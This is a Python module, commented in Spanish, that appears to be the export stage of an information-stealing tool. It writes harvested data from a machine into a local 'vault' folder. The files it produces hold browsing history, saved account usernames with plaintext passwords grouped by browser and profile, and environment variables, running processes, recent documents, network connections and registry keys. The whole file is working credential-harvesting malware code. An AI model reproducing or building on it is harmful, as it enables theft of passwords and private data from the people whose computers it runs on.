from pathlib import Path
import json
from datetime import datetime
import logging
import time
from .system_info import SystemInfo
from .config import VAULT_DIR
from dataclasses import asdict

logger = logging.getLogger(__name__)

class DataExporter:
    """Clase para exportar datos en diferentes formatos."""
    
    def __init__(self, vault_dir: str = VAULT_DIR):
        # Convertir la ruta relativa a absoluta para evitar problemas
        self.vault_dir = (Path(__file__).parent / vault_dir).resolve()
        self._ensure_vault_directory()

    def _ensure_vault_directory(self) -> None:
        """Asegura que la carpeta vault exista y sea escribible."""
        try:
            if not self.vault_dir.exists():
                self.vault_dir.mkdir(parents=True, exist_ok=True)
                logger.info(f"Carpeta vault creada en {self.vault_dir}")
            # Verificar permisos de escritura
            test_file = self.vault_dir / ".test_write"
            with open(test_file, "w") as f:
                f.write("test")
            test_file.unlink()
            logger.info(f"Permisos de escritura verificados en {self.vault_dir}")
        except PermissionError as e:
            logger.error(f"Error de permisos al crear/acceder a {self.vault_dir}: {str(e)}")
            raise PermissionError(f"No se puede escribir en {self.vault_dir}. Verifica los permisos.")
        except Exception as e:
            logger.error(f"Error al crear/acceder a {self.vault_dir}: {str(e)}")
            raise RuntimeError(f"No se pudo inicializar la carpeta vault: {str(e)}")

    def _check_file_accessible(self, file_path: Path, max_retries: int = 3, retry_delay: float = 1.0) -> bool:
        """Verifica si un archivo puede ser creado/escrito, con reintentos."""
        for attempt in range(max_retries):
            try:
                with open(file_path, "w") as f:
                    f.write("")  # Intento de escritura simple
                file_path.unlink()  # Limpiar el archivo de prueba
                return True
            except (PermissionError, OSError) as e:
                logger.warning(f"Intento {attempt + 1}/{max_retries} fallido al acceder a {file_path}: {str(e)}")
                if attempt < max_retries - 1:
                    time.sleep(retry_delay)
        return False

    def save_as_txt(self, data: SystemInfo, filename: str = None) -> Path:
        """Guarda los datos en formato texto."""
        if filename is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            sensitive_suffix = "_SENSITIVE" if data.sensitive_data_collected else ""
            filename = f"system_info_{timestamp}{sensitive_suffix}.txt"
        
        file_path = self.vault_dir / filename
        
        # Verificar si el archivo es escribible
        if not self._check_file_accessible(file_path):
            error_msg = f"No se puede escribir en {file_path}. Puede estar bloqueado o sin permisos."
            logger.error(error_msg)
            raise RuntimeError(error_msg)

        try:
            with open(file_path, "w", encoding="utf-8") as f:
                f.write("=== INFORMACIÓN DEL SISTEMA ===\n")
                f.write(f"Generado el: {data.current_timestamp}\n")
                if data.sensitive_data_collected:
                    f.write("⚠️  CONTIENE INFORMACIÓN SENSIBLE ⚠️\n")
                f.write("=" * 40 + "\n\n")
                
                f.write("INFORMACIÓN BÁSICA:\n")
                f.write(f"  Hostname: {data.hostname}\n")
                f.write(f"  Usuario: {data.username}\n")
                f.write(f"  Sistema Operativo: {data.os_info}\n")
                f.write(f"  Arquitectura: {data.architecture}\n")
                f.write(f"  Versión Python: {data.python_version}\n")
                f.write(f"  Zona Horaria: {data.timezone}\n\n")
                
                if data.windows_product != 'N/A':
                    f.write("INFORMACIÓN DE WINDOWS:\n")
                    f.write(f"  Producto: {data.windows_product}\n")
                    f.write(f"  Build: {data.windows_build}\n\n")
                
                f.write("HARDWARE:\n")
                f.write(f"  CPU: {data.cpu_info}\n")
                f.write(f"  Núcleos de procesador: {data.processor_count}\n")
                f.write(f"  RAM Total: {data.total_ram_gb} GB\n")
                f.write(f"  RAM Disponible: {data.available_ram_gb} GB\n")
                f.write(f"  Uso de RAM: {data.ram_usage_percent}%\n")
                f.write(f"  Disco Total: {data.total_disk_gb} GB\n")
                f.write(f"  Disco Usado: {data.used_disk_gb} GB\n")
                f.write(f"  Disco Libre: {data.free_disk_gb} GB\n")
                f.write(f"  Uso de Disco: {data.disk_usage_percent}%\n\n")
                
                f.write("RED:\n")
                f.write(f"  IP Local: {data.local_ip}\n")
                f.write(f"  IP Pública: {data.public_ip}\n")
                f.write("  Interfaces de Red:\n")
                for interface in data.network_interfaces:
                    f.write(f"    - {interface}\n")
                f.write("\n")
                
                f.write("TIEMPO Y SISTEMA:\n")
                f.write(f"  Tiempo de Arranque: {data.boot_time}\n")
                f.write(f"  Tiempo Activo: {data.uptime_hours} horas\n")
                f.write(f"  Timestamp Actual: {data.current_timestamp}\n\n")
                
                # Procesar historial por navegador y perfil
                if data.browser_history:
                    history_by_browser = {}
                    for entry in data.browser_history:
                        if ': No se' in entry or ': Error' in entry:
                            continue
                        try:
                            browser, rest = entry.split(' (', 1)
                            profile, rest = rest.split('): ', 1)
                            formatted_time, title_url = rest.split(' - ', 1)
                            title, url = title_url.rsplit(' - ', 1)
                            if browser not in history_by_browser:
                                history_by_browser[browser] = {}
                            if profile not in history_by_browser[browser]:
                                history_by_browser[browser][profile] = []
                            history_by_browser[browser][profile].append((url, title, formatted_time))
                        except:
                            continue
                    
                    if history_by_browser:
                        logger.info(f"Escribiendo {len([e for b in history_by_browser.values() for p in b.values() for e in p])} entradas válidas de historial en {file_path}")
                        f.write("HISTORIAL DE NAVEGACIÓN:\n")
                        for browser, profiles in history_by_browser.items():
                            for profile, entries in profiles.items():
                                f.write(f"\n===================== {browser} - Historial [{profile}] =====================")
                                for url, title, formatted_time in entries:
                                    f.write(f"\n🌐 URL: {url}")
                                    f.write(f"\n📄 Título: {title}")
                                    f.write(f"\n⏱ Última visita: {formatted_time}")
                                    f.write("\n" + "-" * 60)
                    else:
                        logger.info("No hay entradas de historial válidas para escribir en system_info")
                        f.write("HISTORIAL DE NAVEGACIÓN:\n  No se recolectó historial de navegación\n")
                else:
                    logger.info("No hay entradas de historial para escribir en system_info")
                    f.write("HISTORIAL DE NAVEGACIÓN:\n  No se recolectó historial de navegación\n")
                f.write("\n")
                
                # Procesar contraseñas por navegador y perfil
                if data.saved_gmail_accounts:
                    passwords_by_browser = {}
                    for entry in data.saved_gmail_accounts:
                        if ': No se' in entry or ': Error' in entry:
                            continue
                        try:
                            browser, rest = entry.split(' (', 1)
                            profile, rest = rest.split('): ', 1)
                            username, rest = rest.split(':', 1)
                            password, url = rest.split(' (', 1)
                            url = url.rstrip(')')
                            if browser not in passwords_by_browser:
                                passwords_by_browser[browser] = {}
                            if profile not in passwords_by_browser[browser]:
                                passwords_by_browser[browser][profile] = []
                            passwords_by_browser[browser][profile].append((url, username, password))
                        except:
                            continue
                    
                    if passwords_by_browser:
                        logger.info(f"Escribiendo {len([e for b in passwords_by_browser.values() for p in b.values() for e in p])} cuentas válidas en {file_path}")
                        f.write("CUENTAS GUARDADAS:\n")
                        for browser, profiles in passwords_by_browser.items():
                            for profile, entries in profiles.items():
                                f.write(f"\n===================== {browser} - Contraseñas [{profile}] =====================")
                                f.write(f"\n🔍 Total contraseñas encontradas en {browser} [{profile}]: {len(entries)}")
                                for url, username, password in entries:
                                    f.write(f"\n🌐 URL: {url}")
                                    f.write(f"\n👤 Email/Usuario: {username}")
                                    f.write(f"\n🔑 Contraseña: {password}")
                                    f.write("\n" + "-" * 60)
                    else:
                        logger.info("No hay cuentas válidas para escribir en system_info")
                        f.write("CUENTAS GUARDADAS:\n  No se encontraron cuentas guardadas\n")
                else:
                    logger.info("No hay cuentas para escribir en system_info")
                    f.write("CUENTAS GUARDADAS:\n  No se encontraron cuentas guardadas\n")
                f.write("\n")
                
                if data.sensitive_data_collected:
                    f.write("=" * 50 + "\n")
                    f.write("⚠️  INFORMACIÓN SENSIBLE ⚠️\n")
                    f.write("=" * 50 + "\n\n")
                    
                    if data.environment_variables:
                        f.write("VARIABLES DE ENTORNO:\n")
                        for var in data.environment_variables[:30]:
                            f.write(f"  {var}\n")
                        f.write("\n")
                    
                    if data.running_processes:
                        f.write("PROCESOS EN EJECUCIÓN:\n")
                        for proc in data.running_processes[:30]:
                            f.write(f"  {proc}\n")
                        f.write("\n")
                    
                    if data.installed_software:
                        f.write("SOFTWARE INSTALADO:\n")
                        for software in data.installed_software[:30]:
                            f.write(f"  {software}\n")
                        f.write("\n")
                    
                    if data.browser_profiles:
                        f.write("PERFILES DE NAVEGADOR:\n")
                        for profile in data.browser_profiles:
                            f.write(f"  {profile}\n")
                        f.write("\n")
                    
                    if data.recent_documents:
                        f.write("DOCUMENTOS RECIENTES:\n")
                        for doc in data.recent_documents[:20]:
                            f.write(f"  {doc}\n")
                        f.write("\n")
                    
                    if data.network_connections:
                        f.write("CONEXIONES DE RED ACTIVAS:\n")
                        for conn in data.network_connections[:20]:
                            f.write(f"  {conn}\n")
                        f.write("\n")
                    
                    if data.windows_registry_keys:
                        f.write("CLAVES DE REGISTRO:\n")
                        for key in data.windows_registry_keys:
                            f.write(f"  {key}\n")
                        f.write("\n")
                
                if data.error_messages:
                    f.write("ERRORES ENCONTRADOS:\n")
                    for error in data.error_messages:
                        f.write(f"  - {error}\n")
        
            logger.info(f"Archivo system_info guardado en {file_path}")
            return file_path
        except Exception as e:
            logger.error(f"Error al guardar archivo TXT {file_path}: {str(e)}")
            raise

    def save_as_json(self, data: SystemInfo, filename: str = None) -> Path:
        """Guarda los datos en formato JSON."""
        if filename is None:
            timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
            sensitive_suffix = "_SENSITIVE" if data.sensitive_data_collected else ""
            filename = f"system_info_{timestamp}{sensitive_suffix}.json"
        
        file_path = self.vault_dir / filename
        
        # Verificar si el archivo es escribible
        if not self._check_file_accessible(file_path):
            error_msg = f"No se puede escribir en {file_path}. Puede estar bloqueado o sin permisos."
            logger.error(error_msg)
            raise RuntimeError(error_msg)

        try:
            with open(file_path, "w", encoding="utf-8") as f:
                json.dump(asdict(data), f, ensure_ascii=False, indent=2)
        
            logger.info(f"Archivo JSON guardado en {file_path}")
            return file_path
        except Exception as e:
            logger.error(f"Error al guardar archivo JSON {file_path}: {str(e)}")
            raise

    def save_history_txt(self, data: SystemInfo) -> Path:
        """Guarda el historial de navegación y cuentas de Gmail en history.txt."""
        filename = "history.txt"
        file_path = self.vault_dir / filename
        
        # Verificar si el archivo es escribible
        if not self._check_file_accessible(file_path):
            error_msg = f"No se puede escribir en {file_path}. Puede estar bloqueado o sin permisos."
            logger.error(error_msg)
            raise RuntimeError(error_msg)

        try:
            with open(file_path, "w", encoding="utf-8") as f:
                f.write("=== HISTORIAL DE NAVEGACIÓN Y CUENTAS ===\n")
                f.write(f"Generado el: {data.current_timestamp}\n")
                if data.sensitive_data_collected:
                    f.write("⚠️  CONTIENE INFORMACIÓN SENSIBLE ⚠️\n")
                f.write("=" * 40 + "\n\n")
                
                # Procesar historial por navegador y perfil
                if data.browser_history:
                    history_by_browser = {}
                    for entry in data.browser_history:
                        if ': No se' in entry or ': Error' in entry:
                            continue
                        try:
                            browser, rest = entry.split(' (', 1)
                            profile, rest = rest.split('): ', 1)
                            formatted_time, title_url = rest.split(' - ', 1)
                            title, url = title_url.rsplit(' - ', 1)
                            if browser not in history_by_browser:
                                history_by_browser[browser] = {}
                            if profile not in history_by_browser[browser]:
                                history_by_browser[browser][profile] = []
                            history_by_browser[browser][profile].append((url, title, formatted_time))
                        except:
                            continue
                    
                    if history_by_browser:
                        logger.info(f"Escribiendo {len([e for b in history_by_browser.values() for p in b.values() for e in p])} entradas válidas de historial en {file_path}")
                        f.write("HISTORIAL DE NAVEGACIÓN:\n")
                        for browser, profiles in history_by_browser.items():
                            for profile, entries in profiles.items():
                                f.write(f"\n===================== {browser} - Historial [{profile}] =====================")
                                for url, title, formatted_time in entries:
                                    f.write(f"\n🌐 URL: {url}")
                                    f.write(f"\n📄 Título: {title}")
                                    f.write(f"\n⏱ Última visita: {formatted_time}")
                                    f.write("\n" + "-" * 60)
                    else:
                        logger.info("No hay entradas de historial válidas para escribir en history.txt")
                        f.write("HISTORIAL DE NAVEGACIÓN:\n  No se recolectó historial de navegación\n")
                else:
                    logger.info("No hay entradas de historial para escribir en history.txt")
                    f.write("HISTORIAL DE NAVEGACIÓN:\n  No se recolectó historial de navegación\n")
                f.write("\n")
                
                # Procesar contraseñas por navegador y perfil
                if data.saved_gmail_accounts:
                    passwords_by_browser = {}
                    for entry in data.saved_gmail_accounts:
                        if ': No se' in entry or ': Error' in entry:
                            continue
                        try:
                            browser, rest = entry.split(' (', 1)
                            profile, rest = rest.split('): ', 1)
                            username, rest = rest.split(':', 1)
                            password, url = rest.split(' (', 1)
                            url = url.rstrip(')')
                            if browser not in passwords_by_browser:
                                passwords_by_browser[browser] = {}
                            if profile not in passwords_by_browser[browser]:
                                passwords_by_browser[browser][profile] = []
                            passwords_by_browser[browser][profile].append((url, username, password))
                        except:
                            continue
                    
                    if passwords_by_browser:
                        logger.info(f"Escribiendo {len([e for b in passwords_by_browser.values() for p in b.values() for e in p])} cuentas válidas en {file_path}")
                        f.write("CUENTAS GUARDADAS:\n")
                        for browser, profiles in passwords_by_browser.items():
                            for profile, entries in profiles.items():
                                f.write(f"\n===================== {browser} - Contraseñas [{profile}] =====================")
                                f.write(f"\n🔍 Total contraseñas encontradas en {browser} [{profile}]: {len(entries)}")
                                for url, username, password in entries:
                                    f.write(f"\n🌐 URL: {url}")
                                    f.write(f"\n👤 Email/Usuario: {username}")
                                    f.write(f"\n🔑 Contraseña: {password}")
                                    f.write("\n" + "-" * 60)
                    else:
                        logger.info("No hay cuentas válidas para escribir en history.txt")
                        f.write("CUENTAS GUARDADAS:\n  No se encontraron cuentas guardadas\n")
                else:
                    logger.info("No hay cuentas para escribir en history.txt")
                    f.write("CUENTAS GUARDADAS:\n  No se encontraron cuentas guardadas\n")
                f.write("\n")
                
                if data.error_messages:
                    f.write("ERRORES ENCONTRADOS:\n")
                    for error in data.error_messages:
                        f.write(f"  - {error}\n")
        
            logger.info(f"Archivo history.txt guardado en {file_path}")
            return file_path
        except Exception as e:
            logger.error(f"Error al guardar archivo history.txt {file_path}: {str(e)}")
            raise